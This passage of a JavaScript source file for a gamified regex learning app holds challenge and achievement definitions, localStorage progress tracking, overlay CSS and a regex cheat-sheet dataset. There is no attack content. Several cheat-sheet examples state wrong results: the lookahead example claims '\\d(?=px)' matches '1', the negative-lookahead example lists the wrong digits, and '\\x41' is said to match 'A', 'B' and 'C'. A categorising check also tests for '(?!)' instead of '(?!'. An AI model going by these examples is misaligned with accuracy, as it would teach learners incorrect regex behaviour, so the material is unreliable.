        testCases: [
          { text: 'a', shouldMatch: true },
          { text: 'e', shouldMatch: true },
          { text: 'b', shouldMatch: false }
        ],
        points: 25,
        difficulty: 'beginner'
      }
    ],
    groups: [
      {
        id: 'group-1',
        title: 'Capture Groups',
        description: 'Use ( ) to group patterns',
        pattern: '(ab)+',
        testCases: [
          { text: 'ab', shouldMatch: true },
          { text: 'abab', shouldMatch: true },
          { text: 'a', shouldMatch: false }
        ],
        points: 30,
        difficulty: 'intermediate'
      }
    ],
    lookarounds: [
      {
        id: 'look-1',
        title: 'Positive Lookahead',
        description: 'Use (?= ) to assert what follows',
        pattern: '\\d(?=px)',
        testCases: [
          { text: '10px', shouldMatch: true },
          { text: '10em', shouldMatch: false }
        ],
        points: 50,
        difficulty: 'advanced'
      }
    ]
  };

  const achievements = [
    {
      id: 'first-steps',
      title: 'First Steps',
      description: 'Complete your first regex challenge',
      icon: '👣',
      points: 10,
      condition: (progress) => progress.completedChallenges >= 1
    },
    {
      id: 'quick-learner',
      title: 'Quick Learner',
      description: 'Complete 5 challenges',
      icon: '🚀',
      points: 25,
      condition: (progress) => progress.completedChallenges >= 5
    },
    {
      id: 'regex-master',
      title: 'Regex Master',
      description: 'Complete 20 challenges',
      icon: '🏆',
      points: 100,
      condition: (progress) => progress.completedChallenges >= 20
    },
    {
      id: 'streak-builder',
      title: 'Streak Builder',
      description: 'Maintain a 7-day practice streak',
      icon: '🔥',
      points: 50,
      condition: (progress) => progress.streak >= 7
    },
    {
      id: 'syntax-savant',
      title: 'Syntax Savant',
      description: 'Master basic syntax concepts',
      icon: '🔤',
      points: 30,
      condition: (progress) => progress.skillMatrix.basicSyntax.level >= 3
    },
    {
      id: 'quantifier-queen',
      title: 'Quantifier Queen',
      description: 'Master quantifier usage',
      icon: '♾️',
      points: 40,
      condition: (progress) => progress.skillMatrix.quantifiers.level >= 3
    }
  ];

  // Load progress from localStorage
  const loadProgress = useCallback(() => {
    try {
      const savedProgress = JSON.parse(localStorage.getItem(STORAGE_KEYS.LEARNING_PROGRESS) || '{}');
      const practiceHistory = JSON.parse(localStorage.getItem(STORAGE_KEYS.PRACTICE_HISTORY) || '[]');
      
      const defaultProgress = {
        userLevel: 'Beginner',
        totalPoints: 0,
        completedChallenges: 0,
        streak: 0,
        lastActivity: null,
        skillMatrix: {
          basicSyntax: { level: 1, points: 0, completed: [] },
          quantifiers: { level: 1, points: 0, completed: [] },
          characterClasses: { level: 1, points: 0, completed: [] },
          groups: { level: 1, points: 0, completed: [] },
          lookarounds: { level: 1, points: 0, completed: [] },
          anchors: { level: 1, points: 0, completed: [] },
          flags: { level: 1, points: 0, completed: [] }
        },
        learningPath: [],
        achievements: []
      };

      const progress = { ...defaultProgress, ...savedProgress, practiceHistory };
      
      // Update user level based on points
      progress.userLevel = calculateUserLevel(progress.totalPoints);
      
      // Check for new achievements
      progress.achievements = checkAchievements(progress);
      
      return progress;
    } catch (error) {
      console.error('Error loading learning progress:', error);
      return {
        userLevel: 'Beginner',
        totalPoints: 0,
        completedChallenges: 0,
        streak: 0,
        lastActivity: null,
        skillMatrix: {
          basicSyntax: { level: 1, points: 0, completed: [] },
          quantifiers: { level: 1, points: 0, completed: [] },
          characterClasses: { level: 1, points: 0, completed: [] },
          groups: { level: 1, points: 0, completed: [] },
          lookarounds: { level: 1, points: 0, completed: [] },
          anchors: { level: 1, points: 0, completed: [] },
          flags: { level: 1, points: 0, completed: [] }
        },
        learningPath: [],
        achievements: [],
        practiceHistory: []
      };
    }
  }, []);

  // Save progress to localStorage
  const saveProgress = useCallback((progress) => {
    try {
      localStorage.setItem(STORAGE_KEYS.LEARNING_PROGRESS, JSON.stringify(progress));
      localStorage.setItem(STORAGE_KEYS.PRACTICE_HISTORY, JSON.stringify(progress.practiceHistory));
    } catch (error) {
      console.error('Error saving learning progress:', error);
    }
  }, []);

  // Calculate user level based on points
  const calculateUserLevel = (points) => {
    if (points >= 500) return 'Expert';
    if (points >= 250) return 'Advanced';
    if (points >= 100) return 'Intermediate';
    if (points >= 25) return 'Beginner+';
    return 'Beginner';
  };

  // Check for new achievements
  const checkAchievements = (progress) => {
    const unlocked = [];
    
    achievements.forEach(achievement => {
      const isUnlocked = achievement.condition(progress);
      const alreadyUnlocked = progress.achievements?.some(a => a.id === achievement.id);
      
      if (isUnlocked && !alreadyUnlocked) {
        unlocked.push({
          ...achievement,
          unlockedAt: new Date().toISOString()
        });
      }
    });
    
    return [...(progress.achievements || []), ...unlocked];
  };

  // Record practice session
  const recordPractice = useCallback((progress, pattern, testText, matches, complexity, success) => {
    const practiceRecord = {
      id: `practice-${Date.now()}`,
      pattern,
      testTextLength: testText?.length || 0,
      matchesCount: matches?.length || 0,
      complexity,
      success,
      timestamp: new Date().toISOString(),
      category: categorizePractice(pattern)
    };

    const updatedProgress = { ...progress };
    
    // Add to practice history
    updatedProgress.practiceHistory = [practiceRecord, ...(updatedProgress.practiceHistory || [])].slice(0, 100);
    
    // Update streak
    updatedProgress.streak = updateStreak(updatedProgress);
    
    // Update last activity
    updatedProgress.lastActivity = new Date().toISOString();
    
    // Award points for practice
    if (success) {
      const pointsEarned = Math.max(1, Math.floor(complexity / 10));
      updatedProgress.totalPoints += pointsEarned;
      updatedProgress.userLevel = calculateUserLevel(updatedProgress.totalPoints);
    }
    
    // Check for new achievements
    updatedProgress.achievements = checkAchievements(updatedProgress);
    
    return updatedProgress;
  }, []);

  // Update streak
  const updateStreak = (progress) => {
    const today = new Date().toDateString();
    const lastActivity = progress.lastActivity ? new Date(progress.lastActivity).toDateString() : null;
    
    if (lastActivity === today) {
      return progress.streak; // Already practiced today
    }
    
    const yesterday = new Date();
    yesterday.setDate(yesterday.getDate() - 1);
    
    if (lastActivity === yesterday.toDateString()) {
      return progress.streak + 1; // Consecutive day
    }
    
    return 1; // New streak
  };

  // Categorize practice for skill matrix
  const categorizePractice = (pattern) => {
    if (pattern.includes('(?=') || pattern.includes('(?!)') || pattern.includes('(?<=') || pattern.includes('(?<!')) {
      return 'lookarounds';
    }
    if (pattern.includes('(') && pattern.includes(')')) {
      return 'groups';
    }
    if (pattern.includes('[') && pattern.includes(']')) {
      return 'characterClasses';
    }
    if (pattern.includes('*') || pattern.includes('+') || pattern.includes('?') || pattern.includes('{')) {
      return 'quantifiers';
    }
    if (pattern.includes('^') || pattern.includes('$')) {
      return 'anchors';
    }
    return 'basicSyntax';
  };

  // Complete a challenge
  const completeChallenge = useCallback((progress, challengeId, skillCategory) => {
    const challenge = Object.values(learningChallenges)
      .flat()
      .find(c => c.id === challengeId);
    
    if (!challenge) return progress;

    const updatedProgress = { ...progress };
    
    // Mark challenge as completed
    if (!updatedProgress.skillMatrix[skillCategory].completed.includes(challengeId)) {
      updatedProgress.skillMatrix[skillCategory].completed.push(challengeId);
      
      // Award points
      updatedProgress.totalPoints += challenge.points;
      updatedProgress.completedChallenges += 1;
      
      // Update skill level
      const skill = updatedProgress.skillMatrix[skillCategory];
      skill.points += challenge.points;
      skill.level = Math.min(5, Math.floor(skill.points / 50) + 1);
      
      // Update user level
      updatedProgress.userLevel = calculateUserLevel(updatedProgress.totalPoints);
      
      // Update streak
      updatedProgress.streak = updateStreak(updatedProgress);
      updatedProgress.lastActivity = new Date().toISOString();
      
      // Check for new achievements
      updatedProgress.achievements = checkAchievements(updatedProgress);
      
      // Add to learning path
      updatedProgress.learningPath = [
        {
          challengeId,
          skillCategory,
          points: challenge.points,
          timestamp: new Date().toISOString()
        },
        ...updatedProgress.learningPath
      ].slice(0, 50);
    }
    
    return updatedProgress;
  }, []);

  // Get recommended challenges
  const getRecommendedChallenges = (progress) => {
    const recommendations = [];
    
    // Find weakest skills
    const skillLevels = Object.entries(progress.skillMatrix)
      .map(([category, data]) => ({ category, level: data.level }))
      .sort((a, b) => a.level - b.level);
    
    // Recommend challenges from weakest skills
    skillLevels.slice(0, 2).forEach(({ category }) => {
      const availableChallenges = learningChallenges[category]?.filter(
        challenge => !progress.skillMatrix[category].completed.includes(challenge.id)
      ) || [];
      
      recommendations.push(...availableChallenges.slice(0, 2));
    });
    
    return recommendations.slice(0, 3);
  };

  // Get progress statistics
  const getProgressStats = (progress) => {
    const totalChallenges = Object.values(learningChallenges).flat().length;
    const completedChallenges = progress.completedChallenges;
    const completionRate = totalChallenges > 0 ? (completedChallenges / totalChallenges) * 100 : 0;
    
    const skillProgress = Object.entries(progress.skillMatrix).map(([category, data]) => ({
      category,
      level: data.level,
      progress: (data.completed.length / (learningChallenges[category]?.length || 1)) * 100,
      nextLevelPoints: Math.max(0, (data.level * 50) - data.points)
    }));
    
    return {
      totalChallenges,
      completedChallenges,
      completionRate,
      skillProgress,
      nextLevel: calculateNextLevel(progress.totalPoints)
    };
  };

  const calculateNextLevel = (points) => {
    const levels = [
      { name: 'Beginner+', points: 25 },
      { name: 'Intermediate', points: 100 },
      { name: 'Advanced', points: 250 },
      { name: 'Expert', points: 500 }
    ];
    
    return levels.find(level => points < level.points) || null;
  };

  // Reset progress
  const resetProgress = () => {
    localStorage.removeItem(STORAGE_KEYS.LEARNING_PROGRESS);
    localStorage.removeItem(STORAGE_KEYS.PRACTICE_HISTORY);
    return loadProgress();
  };

  return {
    loadProgress,
    saveProgress,
    recordPractice,
    completeChallenge,
    getRecommendedChallenges,
    getProgressStats,
    learningChallenges,
    resetProgress,
    achievements
  };
};

// Add CSS for keyboard shortcuts
const keyboardShortcutsCSS = `
/* Keyboard Shortcuts Styles */
.shortcut-feedback {
  position: fixed;
  top: 20px;
  right: 20px;
  background: var(--accent-color);
  color: white;
  padding: 10px 15px;
  border-radius: 6px;
  font-size: 14px;
  font-weight: bold;
  z-index: 10000;
  box-shadow: 0 4px 12px rgba(0, 0, 0, 0.15);
  animation: slideInRight 0.3s ease, fadeOut 0.3s ease 1.5s forwards;
}

@keyframes slideInRight {
  from {
    transform: translateX(100%);
    opacity: 0;
  }
  to {
    transform: translateX(0);
    opacity: 1;
  }
}

@keyframes fadeOut {
  to {
    opacity: 0;
    transform: translateX(100%);
  }
}

/* Shortcuts Help Overlay */
.shortcuts-help-overlay {
  position: fixed;
  top: 0;
  left: 0;
  right: 0;
  bottom: 0;
  background: white;
  display: flex;
  align-items: center;
  justify-content: center;
  z-index: 1000;
  padding: 20px;
}

.shortcuts-help-panel {
  background: var(--card-bg);
  border-radius: 12px;
  width: 90%;
  max-width: 800px;
  max-height: 90vh;
  display: flex;
  flex-direction: column;
  overflow: hidden;
  box-shadow: 0 20px 40px rgba(0, 0, 0, 0.3);
}

.shortcuts-help-header {
  display: flex;
  justify-content: space-between;
  align-items: center;
  padding: 20px;
  border-bottom: 1px solid var(--border-color);
  background: var(--bg-secondary);
}

.shortcuts-help-header h2 {
  margin: 0;
  color: var(--accent-color);
}

.shortcuts-help-content {
  flex: 1;
  overflow-y: auto;
  padding: 20px;
}

.shortcuts-categories {
  display: grid;
  grid-template-columns: repeat(auto-fit, minmax(300px, 1fr));
  gap: 20px;
  margin-bottom: 20px;
}

.shortcuts-category h3 {
  margin-bottom: 15px;
  color: var(--accent-color);
  font-size: 1.1em;
  border-bottom: 2px solid var(--border-color);
  padding-bottom: 8px;
}

.shortcuts-list {
  display: flex;
  flex-direction: column;
  gap: 8px;
}

.shortcut-item {
  display: flex;
  align-items: center;
  gap: 15px;
  padding: 10px;
  background: var(--bg-secondary);
  border-radius: 6px;
  transition: all 0.2s ease;
  border-left: 3px solid transparent;
}

.shortcut-item:hover {
  background: var(--bg-primary);
}

.shortcut-item.active {
  border-left-color: var(--accent-color);
  background: rgba(var(--accent-color-rgb), 0.1);
}

.shortcut-keys {
  min-width: 120px;
  font-family: 'Monaco', 'Menlo', 'Ubuntu Mono', monospace;
  font-size: 0.85em;
}

.shortcut-keys kbd {
  display: inline-block;
  padding: 2px 6px;
  background: var(--bg-primary);
  border: 1px solid var(--border-color);
  border-radius: 4px;
  font-size: 0.8em;
  font-weight: 600;
  color: var(--text-primary);
  box-shadow: 0 2px 0 var(--border-color);
  margin: 0 2px;
  line-height: 1;
}

.shortcut-description {
  flex: 1;
  font-size: 0.9em;
  color: var(--text-secondary);
}

.shortcuts-footer {
  border-top: 1px solid var(--border-color);
  padding-top: 20px;
  display: grid;
  grid-template-columns: 2fr 1fr;
  gap: 30px;
}

.shortcuts-tips h4 {
  margin-bottom: 10px;
  color: var(--accent-color);
}

.shortcuts-tips ul {
  margin: 0;
  padding-left: 20px;
  color: var(--text-secondary);
  font-size: 0.9em;
  line-height: 1.4;
}

.shortcuts-tips li {
  margin-bottom: 5px;
}

.shortcuts-tips kbd {
  display: inline-block;
  padding: 1px 4px;
  background: var(--bg-primary);
  border: 1px solid var(--border-color);
  border-radius: 3px;
  font-size: 0.8em;
  font-family: monospace;
}

.shortcuts-settings {
  display: flex;
  flex-direction: column;
  gap: 10px;
}

.setting-toggle {
  display: flex;
  align-items: center;
  gap: 10px;
  cursor: pointer;
  font-size: 0.9em;
  color: var(--text-secondary);
}

.toggle-slider {
  position: relative;
  width: 40px;
  height: 20px;
  background: var(--border-color);
  border-radius: 10px;
  transition: background 0.3s ease;
}

.toggle-slider:after {
  content: '';
  position: absolute;
  width: 16px;
  height: 16px;
  background: white;
  border-radius: 50%;
  top: 2px;
  left: 2px;
  transition: transform 0.3s ease;
}

.setting-toggle input:checked + .toggle-slider {
  background: var(--accent-color);
}

.setting-toggle input:checked + .toggle-slider:after {
  transform: translateX(20px);
}

.setting-toggle input {
  display: none;
}

/* Shortcut Indicator */
.shortcut-indicator {
  position: fixed;
  bottom: 20px;
  right: 20px;
  z-index: 100;
  display: flex;
  flex-direction: column;
  gap: 10px;
}

.indicator-btn {
  background: var(--accent-color);
  color: white;
  border: none;
  border-radius: 50%;
  width: 50px;
  height: 50px;
  display: flex;
  align-items: center;
  justify-content: center;
  cursor: pointer;
  font-size: 1.2em;
  box-shadow: 0 4px 12px rgba(0, 0, 0, 0.2);
  transition: all 0.3s ease;
  position: relative;
}

.indicator-btn:hover {
  transform: scale(1.1);
  box-shadow: 0 6px 16px rgba(0, 0, 0, 0.3);
}

.active-count {
  position: absolute;
  top: -5px;
  right: -5px;
  background: #ff4444;
  color: white;
  border-radius: 50%;
  width: 20px;
  height: 20px;
  font-size: 0.7em;
  display: flex;
  align-items: center;
  justify-content: center;
  font-weight: bold;
}

.shortcuts-disabled {
  background: #ffaa00;
  color: white;
  border-radius: 50%;
  width: 30px;
  height: 30px;
  display: flex;
  align-items: center;
  justify-content: center;
  font-size: 0.9em;
  animation: pulse 2s infinite;
}

@keyframes pulse {
  0% { opacity: 1; }
  50% { opacity: 0.5; }
  100% { opacity: 1; }
}

/* Responsive Design */
@media (max-width: 768px) {
  .shortcuts-help-panel {
    width: 95%;
    max-height: 95vh;
  }
  
  .shortcuts-categories {
    grid-template-columns: 1fr;
  }
  
  .shortcuts-footer {
    grid-template-columns: 1fr;
    gap: 20px;
  }
  
  .shortcut-item {
    flex-direction: column;
    align-items: flex-start;
    gap: 8px;
  }
  
  .shortcut-keys {
    min-width: auto;
  }
  
  .shortcut-indicator {
    bottom: 10px;
    right: 10px;
  }
  
  .indicator-btn {
    width: 40px;
    height: 40px;
    font-size: 1em;
  }
}

/* Focus styles for accessibility */
.pattern-input:focus,
.test-textarea:focus {
  box-shadow: 0 0 0 2px var(--accent-color);
  outline: none;
}

/* Highlight active elements */
.presets-section:focus-within {
  box-shadow: 0 0 0 2px var(--accent-color);
  border-radius: 8px;
}
`;

const regexCheatSheetData = {
  categories: {
    anchors: {
      name: 'Anchors',
      icon: '⚓',
      description: 'Position matching'
    },
    characterClasses: {
      name: 'Character Classes',
      icon: '🔤',
      description: 'Character sets and groups'
    },
    quantifiers: {
      name: 'Quantifiers',
      icon: '♾️',
      description: 'Repetition and counting'
    },
    groups: {
      name: 'Groups & References',
      icon: '👥',
      description: 'Grouping and backreferences'
    },
    lookarounds: {
      name: 'Lookarounds',
      icon: '👀',
      description: 'Conditional matching'
    },
    escapes: {
      name: 'Escape Sequences',
      icon: '🔒',
      description: 'Special character matching'
    },
    flags: {
      name: 'Flags',
      icon: '🚩',
      description: 'Pattern modifiers'
    },
    commonPatterns: {
      name: 'Common Patterns',
      icon: '📝',
      description: 'Ready-to-use patterns'
    }
  },
  
  items: [
    // Anchors
    {
      syntax: '^',
      name: 'Start of String',
      category: 'anchors',
      description: 'Matches the beginning of the string',
      examples: [
        {
          pattern: '^Hello',
          test: 'Hello world',
          matches: ['Hello'],
          description: 'Matches "Hello" only at the start'
        },
        {
          pattern: '^Hello',
          test: 'Say Hello',
          matches: [],
          description: 'No match - "Hello" not at start'
        }
      ],
      notes: 'In multiline mode (m flag), matches start of each line',
      usage: 'Validation, pattern enforcement'
    },
    {
      syntax: '$',
      name: 'End of String',
      category: 'anchors',
      description: 'Matches the end of the string',
      examples: [
        {
          pattern: 'world$',
          test: 'Hello world',
          matches: ['world'],
          description: 'Matches "world" only at the end'
        },
        {
          pattern: 'world$',
          test: 'world peace',
          matches: [],
          description: 'No match - "world" not at end'
        }
      ],
      notes: 'In multiline mode (m flag), matches end of each line',
      usage: 'Validation, file extensions'
    },
    {
      syntax: '\\b',
      name: 'Word Boundary',
      category: 'anchors',
      description: 'Matches a word boundary (between \\w and \\W)',
      examples: [
        {
          pattern: '\\bcat\\b',
          test: 'cat category catfish',
          matches: ['cat'],
          description: 'Matches standalone "cat" only'
        },
        {
          pattern: '\\b\\w{3}\\b',
          test: 'the cat sat',
          matches: ['the', 'cat', 'sat'],
          description: 'Matches all 3-letter words'
        }
      ],
      notes: 'Useful for whole word matching, \\B matches non-word boundary',
      usage: 'Word search, tokenization'
    },

    // Character Classes
    {
      syntax: '.',
      name: 'Any Character',
      category: 'characterClasses',
      description: 'Matches any single character except newline',
      examples: [
        {
          pattern: 'a.c',
          test: 'abc adc a c',
          matches: ['abc', 'adc', 'a c'],
          description: 'Matches any character between a and c'
        }
      ],
      notes: 'Use s flag to make . match newlines',
      usage: 'Wildcard matching'
    },
    {
      syntax: '[abc]',
      name: 'Character Set',
      category: 'characterClasses',
      description: 'Matches any one of the characters a, b, or c',
      examples: [
        {
          pattern: '[aeiou]',
          test: 'hello world',
          matches: ['e', 'o', 'o'],
          description: 'Matches all vowels'
        },
        {
          pattern: '[0-9]',
          test: 'Room 101',
          matches: ['1', '0', '1'],
          description: 'Matches all digits'
        }
      ],
      notes: 'Use - for ranges: [a-z], [0-9], [A-Za-z0-9_]',
      usage: 'Character validation, filtering'
    },
    {
      syntax: '[^abc]',
      name: 'Negated Character Set',
      category: 'characterClasses',
      description: 'Matches any character NOT a, b, or c',
      examples: [
        {
          pattern: '[^aeiou]',
          test: 'hello',
          matches: ['h', 'l', 'l'],
          description: 'Matches all non-vowels'
        }
      ],
      notes: 'The ^ must be the first character in the set',
      usage: 'Exclusion, filtering'
    },
    {
      syntax: '\\d',
      name: 'Digit',
      category: 'characterClasses',
      description: 'Matches any digit (0-9)',
      examples: [
        {
          pattern: '\\d+',
          test: 'Room 101',
          matches: ['101'],
          description: 'Matches sequence of digits'
        }
      ],
      notes: 'Equivalent to [0-9], \\D matches non-digits',
      usage: 'Number extraction, validation'
    },
    {
      syntax: '\\w',
      name: 'Word Character',
      category: 'characterClasses',
      description: 'Matches any word character (a-z, A-Z, 0-9, _)',
      examples: [
        {
          pattern: '\\w+',
          test: 'hello_world123!',
          matches: ['hello_world123'],
          description: 'Matches word characters until !'
        }
      ],
      notes: 'Equivalent to [a-zA-Z0-9_], \\W matches non-word characters',
      usage: 'Identifier matching, tokenization'
    },
    {
      syntax: '\\s',
      name: 'Whitespace',
      category: 'characterClasses',
      description: 'Matches any whitespace character',
      examples: [
        {
          pattern: '\\s+',
          test: 'hello    world',
          matches: ['    '],
          description: 'Matches multiple spaces'
        }
      ],
      notes: 'Includes space, tab, newline, \\S matches non-whitespace',
      usage: 'Text parsing, normalization'
    },

    // Quantifiers
    {
      syntax: '*',
      name: 'Zero or More',
      category: 'quantifiers',
      description: 'Matches 0 or more of the preceding element',
      examples: [
        {
          pattern: 'a*',
          test: 'aaabba',
          matches: ['aaa', '', '', 'a'],
          description: 'Matches sequences of a (including empty)'
        }
      ],
      notes: 'Greedy by default, use *? for lazy matching',
      usage: 'Optional content, repetition'
    },
    {
      syntax: '+',
      name: 'One or More',
      category: 'quantifiers',
      description: 'Matches 1 or more of the preceding element',
      examples: [
        {
          pattern: 'a+',
          test: 'aaabba',
          matches: ['aaa', 'a'],
          description: 'Matches sequences of a (at least one)'
        }
      ],
      notes: 'Greedy by default, use +? for lazy matching',
      usage: 'Required repetition'
    },
    {
      syntax: '?',
      name: 'Zero or One',
      category: 'quantifiers',
      description: 'Matches 0 or 1 of the preceding element',
      examples: [
        {
          pattern: 'colou?r',
          test: 'color colour',
          matches: ['color', 'colour'],
          description: 'Matches both spellings'
        }
      ],
      notes: 'Makes the preceding element optional',
      usage: 'Optional elements, variations'
    },
    {
      syntax: '{n}',
      name: 'Exactly n',
      category: 'quantifiers',
      description: 'Matches exactly n occurrences',
      examples: [
        {
          pattern: '\\d{3}',
          test: '123 4567',
          matches: ['123', '456'],
          description: 'Matches exactly 3 digits'
        }
      ],
      notes: 'n must be a positive integer',
      usage: 'Fixed length matching'
    },
    {
      syntax: '{n,}',
      name: 'n or More',
      category: 'quantifiers',
      description: 'Matches n or more occurrences',
      examples: [
        {
          pattern: '\\d{3,}',
          test: '123 4567',
          matches: ['123', '4567'],
          description: 'Matches 3 or more digits'
        }
      ],
      notes: 'Minimum repetition count',
      usage: 'Minimum length validation'
    },
    {
      syntax: '{n,m}',
      name: 'Between n and m',
      category: 'quantifiers',
      description: 'Matches between n and m occurrences',
      examples: [
        {
          pattern: '\\d{2,4}',
          test: '1 12 123 1234 12345',
          matches: ['12', '123', '1234', '1234'],
          description: 'Matches 2-4 digits'
        }
      ],
      notes: 'Inclusive range, m must be >= n',
      usage: 'Length range validation'
    },

    // Groups & References
    {
      syntax: '(abc)',
      name: 'Capture Group',
      category: 'groups',
      description: 'Groups patterns and captures the match',
      examples: [
        {
          pattern: '(\\d{3})-(\\d{3})',
          test: '123-456',
          matches: ['123-456'],
          description: 'Captures area code and number separately'
        }
      ],
      notes: 'Access captured groups with $1, $2, etc.',
      usage: 'Data extraction, substitution'
    },
    {
      syntax: '(?:abc)',
      name: 'Non-capturing Group',
      category: 'groups',
      description: 'Groups patterns without capturing',
      examples: [
        {
          pattern: '(?:https?|ftp)://',
          test: 'http://example.com ftp://server.com',
          matches: ['http://', 'ftp://'],
          description: 'Matches protocols without capturing'
        }
      ],
      notes: 'Improves performance for unused groups',
      usage: 'Grouping without capture'
    },
    {
      syntax: '\\1, \\2, ...',
      name: 'Backreference',
      category: 'groups',
      description: 'Reference to captured groups',
      examples: [
        {
          pattern: '(\\w+) \\1',
          test: 'hello hello world world',
          matches: ['hello hello', 'world world'],
          description: 'Matches repeated words'
        }
      ],
      notes: '\\n refers to the nth capture group',
      usage: 'Duplicate detection, validation'
    },

    // Lookarounds
    {
      syntax: '(?=abc)',
      name: 'Positive Lookahead',
      category: 'lookarounds',
      description: 'Asserts that what follows matches abc',
      examples: [
        {
          pattern: '\\d(?=px)',
          test: '10px 20em',
          matches: ['1'],
          description: 'Matches digit only if followed by "px"'
        }
      ],
      notes: 'Zero-width assertion - doesn\'t consume characters',
      usage: 'Conditional matching, validation'
    },
    {
      syntax: '(?!abc)',
      name: 'Negative Lookahead',
      category: 'lookarounds',
      description: 'Asserts that what follows does NOT match abc',
      examples: [
        {
          pattern: '\\d(?!px)',
          test: '10px 20em',
          matches: ['0', '2'],
          description: 'Matches digit only if NOT followed by "px"'
        }
      ],
      notes: 'Zero-width assertion',
      usage: 'Exclusion, validation'
    },
    {
      syntax: '(?<=abc)',
      name: 'Positive Lookbehind',
      category: 'lookarounds',
      description: 'Asserts that what precedes matches abc',
      examples: [
        {
          pattern: '(?<=\\$)\\d+',
          test: 'Price: $100 €200',
          matches: ['100'],
          description: 'Matches numbers only if preceded by "$"'
        }
      ],
      notes: 'Not supported in all browsers, fixed-length in some engines',
      usage: 'Context-aware matching'
    },
    {
      syntax: '(?<!abc)',
      name: 'Negative Lookbehind',
      category: 'lookarounds',
      description: 'Asserts that what precedes does NOT match abc',
      examples: [
        {
          pattern: '(?<!\\$)\\d+',
          test: 'Price: $100 200',
          matches: ['200'],
          description: 'Matches numbers only if NOT preceded by "$"'
        }
      ],
      notes: 'Not supported in all browsers, fixed-length in some engines',
      usage: 'Context-aware exclusion'
    },

    // Escape Sequences
    {
      syntax: '\\t',
      name: 'Tab',
      category: 'escapes',
      description: 'Matches a tab character',
      examples: [
        {
          pattern: 'name\\tvalue',
          test: 'name\tvalue',
          matches: ['name\tvalue'],
          description: 'Matches tab-separated values'
        }
      ],
      notes: 'Use \\\\ for literal backslash',
      usage: 'TSV parsing, formatting'
    },
    {
      syntax: '\\n',
      name: 'Newline',
      category: 'escapes',
      description: 'Matches a newline character',
      examples: [
        {
          pattern: '^.*$',
          test: 'line1\nline2',
          matches: ['line1', 'line2'],
          description: 'Matches each line (with m flag)'
        }
      ],
      notes: 'Use m flag for multi-line matching',
      usage: 'Multi-line parsing'
    },
    {
      syntax: '\\xXX',
      name: 'Hex Character',
      category: 'escapes',
      description: 'Matches character with hex code XX',
      examples: [
        {
          pattern: '\\x41',
          test: 'ABC',
          matches: ['A', 'B', 'C'],
          description: 'Matches "A" (hex 41)'
        }
      ],
      notes: 'XX is two hexadecimal digits',
      usage: 'Special character matching'
    },
    {
      syntax: '\\uXXXX',
      name: 'Unicode Character',
      category: 'escapes',
      description: 'Matches Unicode character with code XXXX',
      examples: [
        {
          pattern: '\\u00A9',
          test: 'Copyright © 2023',
          matches: ['©'],
          description: 'Matches copyright symbol'
        }
      ],
      notes: 'XXXX is four hexadecimal digits',
      usage: 'Unicode character matching'
    },

    // Flags
    {
      syntax: 'g',
      name: 'Global',
      category: 'flags',
      description: 'Find all matches (not just first)',
      examples: [
        {
          pattern: 'a',
          test: 'abc abc',
          matches: ['a', 'a'],
          description: 'Finds all "a" characters'
        }
      ],
      notes: 'Required for multiple matches',
      usage: 'Multiple match extraction'
    },
    {
      syntax: 'i',
      name: 'Case Insensitive',
      category: 'flags',
      description: 'Case-insensitive matching',
      examples: [
        {
          pattern: 'hello',
          test: 'Hello HELLO',
          matches: ['Hello', 'HELLO'],
          description: 'Matches all case variations'
        }
      ],
      notes: 'Matches both uppercase and lowercase',
      usage: 'Case-insensitive search'
    },
    {
      syntax: 'm',
      name: 'Multiline',
      category: 'flags',
      description: '^ and $ match start/end of each line',
      examples: [
        {
          pattern: '^\\w+',
          test: 'hello\nworld',
          matches: ['hello', 'world'],
          description: 'Matches first word of each line'
        }
      ],
      notes: 'Changes behavior of ^ and $ anchors',
      usage: 'Multi-line text processing'
    },
    {
      syntax: 's',
      name: 'Dot All',
      category: 'flags',
      description: 'Dot (.) matches newline characters',
      examples: [
        {
          pattern: 'a.*z',
          test: 'a\nb\nc\nz',
          matches: ['a\nb\nc\nz'],
          description: 'Matches across multiple lines'
        }
      ],
      notes: 'Makes . match everything including newlines',
      usage: 'Multi-line content matching'
    },

    // Common Patterns
    {
      syntax: '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}',
      name: 'Email Address',
      category: 'commonPatterns',
      description: 'Matches most email addresses',
      examples: [
        {
          pattern: '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}',
          test: 'user@example.com admin@test.co.uk',
          matches: ['user@example.com', 'admin@test.co.uk'],
          description: 'Matches valid email addresses'
        }
      ],
      notes: 'Basic validation - may need adjustment for edge cases',
      usage: 'Email validation, extraction'
    },
    {
      syntax: 'https?:\\/\\/(?:www\\.)?[-a-zA-Z0-9@:%._\\+~#=]{1,256}\\.[a-zA-Z0-9()]{1,6}\\b(?:[-a-zA-Z0-9()@:%_\\+.~#?&\\/=]*)',
      name: 'URL',
      category: 'commonPatterns',
      description: 'Matches HTTP/HTTPS URLs',
      examples: [
        {
          pattern: 'https?:\\/\\/(?:www\\.)?[-a-zA-Z0-9@:%._\\+~#=]{1,256}\\.[a-zA-Z0-9()]{1,6}\\b(?:[-a-zA-Z0-9()@:%_\\+.~#?&\\/=]*)',
          test: 'Visit https://example.com and http://test.org/path',
          matches: ['https://example.com', 'http://test.org/path'],
          description: 'Matches URLs with protocols'
        }
      ],
      notes: 'Comprehensive URL matching',
      usage: 'URL extraction, validation'
    },
    {
      syntax: '\\b\\d{3}[-.]?\\d{3}[-.]?\\d{4}\\b',
      name: 'US Phone Number',
      category: 'commonPatterns',
      description: 'Matches US phone number formats',
      examples: [
        {
          pattern: '\\b\\d{3}[-.]?\\d{3}[-.]?\\d{4}\\b',
          test: 'Call 123-456-7890 or 123.456.7890',
          matches: ['123-456-7890', '123.456.7890'],
          description: 'Matches various US phone formats'
        }
      ],
      notes: 'Adjust for international formats',
      usage: 'Phone number extraction'
    },
    {
      syntax: '\\b(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\\.(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\\.(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\\.(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\\b',
      name: 'IPv4 Address',
      category: 'commonPatterns',
      description: 'Matches valid IPv4 addresses',
      examples: [
        {
